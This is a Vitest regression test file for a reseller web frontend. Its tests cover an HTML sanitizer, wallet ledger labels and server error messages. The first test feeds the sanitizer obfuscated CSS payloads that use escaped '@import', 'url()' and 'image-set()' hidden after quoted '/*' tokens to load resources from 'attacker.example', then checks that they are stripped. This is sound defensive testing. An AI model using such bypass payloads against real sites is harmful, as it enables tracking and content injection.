/*
Copyright (C) 2023-2026 QuantumNous

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU Affero General Public License as
published by the Free Software Foundation, either version 3 of the
License, or (at your option) any later version.

This program is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
GNU Affero General Public License for more details.

You should have received a copy of the GNU Affero General Public License
along with this program. If not, see <https://www.gnu.org/licenses/>.

For commercial licensing, please contact support@quantumnous.com
*/
// @vitest-environment jsdom
import { QueryClient, QueryClientProvider } from '@tanstack/react-query'
import { cleanup, render, screen } from '@testing-library/react'
import i18next, { type TFunction } from 'i18next'
import { afterEach, describe, expect, it, vi } from 'vitest'

import { HtmlContent } from '@/components/html-content'
import { siteWalletLedgerTypeLabel } from '@/features/reseller/shared/site-wallet-labels'
import { SiteWalletLedger } from '@/features/reseller/shared/site-wallet-ledger'
import { getServerMessage } from '@/lib/server-error-message'
import { useAuthStore } from '@/stores/auth-store'

vi.mock('react-i18next', () => ({
  useTranslation: () => ({
    t: (key: string) => key,
    i18n: { language: 'en', resolvedLanguage: 'en' },
  }),
}))

afterEach(() => {
  cleanup()
  useAuthStore.setState((state) => ({
    auth: { ...state.auth, user: null },
  }))
})

describe('Round 7 Batch C regressions', () => {
  it('blocks CSS url(), image-set(), and @import obfuscated after quoted /* tokens (R7-P1-07)', () => {
    const html = [
      '<style>',
      '@x "/*"; @\\69mport "https://attacker.example/evil.css";',
      '.a{content:"/*";background-image:\\75rl("https://attacker.example/track.png")}',
      '</style>',
      '<div style=\'--a:"/*";background:\\69mage-set("https://attacker.example/track2.png" 1x)\'>x</div>',
    ].join('\n')

    const { container } = render(
      <HtmlContent content={html} variant='subsite-isolated' />
    )
    const rendered = container.firstElementChild?.shadowRoot?.innerHTML ?? ''
    expect(rendered).not.toContain('attacker.example')
    expect(rendered).not.toMatch(/@import/i)
    expect(rendered).not.toMatch(/url\s*\(/i)
    expect(rendered).not.toMatch(/image-set\s*\(/i)
  })

  it('displays explicit margin refund and principal refund labels and preserves site_margin_refund ref_id (R7-P2-07)', async () => {
    const t = ((key: string) => key) as unknown as TFunction
    expect(siteWalletLedgerTypeLabel(t, 'margin_refund_freeze')).toBe(
      'Margin refund held'
    )
    expect(siteWalletLedgerTypeLabel(t, 'margin_refund_release')).toBe(
      'Margin refund returned'
    )
    expect(siteWalletLedgerTypeLabel(t, 'margin_refund_paid')).toBe(
      'Margin refund paid'
    )
    expect(siteWalletLedgerTypeLabel(t, 'principal_refund')).toBe(
      'Operating principal returned'
    )

    useAuthStore.setState((state) => ({
      auth: {
        ...state.auth,
        user: {
          id: 1,
          username: 'root',
          role: 100,
        } as typeof state.auth.user,
      },
    }))
    const queryClient = new QueryClient({
      defaultOptions: { queries: { retry: false } },
    })
    render(
      <QueryClientProvider client={queryClient}>
        <SiteWalletLedger
          label='Ledger'
          queryKey={['r7-test-ledger']}
          kinds={['margin']}
          fetchPage={async () => ({
            page: 1,
            page_size: 20,
            total: 1,
            items: [
              {
                id: 1,
                site_id: 7,
                wallet_id: 10,
                wallet_kind: 'margin',
                type: 'margin_refund_freeze',
                delta: '0',
                hold_delta: '100',
                balance_before: '100',
                balance_after: '100',
                ref_type: 'site_margin_refund',
                ref_id: 'site:7:margin-refund-abc123',
                reason: '',
                operator_id: 0,
                allow_overdraft: false,
                created_at: 1700000000,
              },
            ],
          })}
        />
      </QueryClientProvider>
    )
    expect(await screen.findByText('Margin refund held')).toBeTruthy()
    expect(screen.getByText('site:7:margin-refund-abc123')).toBeTruthy()
  })

  it('preserves active margin-refund, orphan-reconciliation, gift-review, and delete-precheck errors while scrubbing retired refund text', () => {
    const tSpy = vi
      .spyOn(i18next, 't')
      .mockImplementation(((key: string) => key) as never)
    try {
      expect(
        getServerMessage({
          message_key:
            'Outstanding negative balance must be cleared before margin refund',
          message:
            'Outstanding negative balance must be cleared before margin refund',
        })
      ).toBe(
        'Outstanding negative balance must be cleared before margin refund'
      )

      expect(
        getServerMessage({
          message_key:
            'Terminate active manual refunds bound to this external reversal before resolving',
          message:
            'Terminate active manual refunds bound to this external reversal before resolving',
        })
      ).toBe(
        'Terminate active manual refunds bound to this external reversal before resolving'
      )

      expect(
        getServerMessage({
          message_key:
            'Complete or terminate the active refund before approving this gift',
          message:
            'Complete or terminate the active refund before approving this gift',
        })
      ).toBe(
        'Complete or terminate the active refund before approving this gift'
      )

      expect(
        getServerMessage({
          message: 'Finish unfinished refunds before deleting this account',
        })
      ).toBe('Finish unfinished refunds before deleting this account')

      // Retired manual customer top-up refund text remains scrubbed.
      expect(
        getServerMessage({
          message_key: 'Only credited orders can be refunded',
          message: 'Only credited orders can be refunded',
        })
      ).toBe('Please contact support about this order.')
    } finally {
      tSpy.mockRestore()
    }
  })
})
